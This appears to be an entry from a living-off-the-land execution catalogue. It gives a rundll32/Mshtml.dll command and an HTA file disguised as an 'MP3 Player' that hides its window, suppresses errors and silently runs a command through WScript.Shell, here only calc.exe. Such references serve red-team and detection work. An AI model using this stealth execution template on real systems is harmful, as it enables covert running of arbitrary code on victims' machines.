# PolygLOtL / Living-off-the-Land Executions / mshta.exe
- `rundll32.exe Mshtml.dll,PrintHTML C:\Windows\Temp\file.hta`
- html application code:
    ```html
    <html>
        <head>
            <HTA:APPLICATION ID="MP3Player" APPLICATIONNAME="MP3 Player" SINGLEINSTANCE="yes" BORDER="none" WINDOWSTATE="minimize" SHOWINTASKBAR="no"/>
            <script>
                window.onerror = function() {
                    return true;
                };
                window.resizeTo(1,1);
                window.moveTo(-2000,-2000);
                window.onload = function() {{
                    var shell = new ActiveXObject("WScript.Shell");
                    shell.Run("cmd.exe /c start calc.exe", 0, false);
                    window.close();
                }}
            </script>
        </head>
        <body style="visibility:hidden">
        </body>
    </html>
    ```
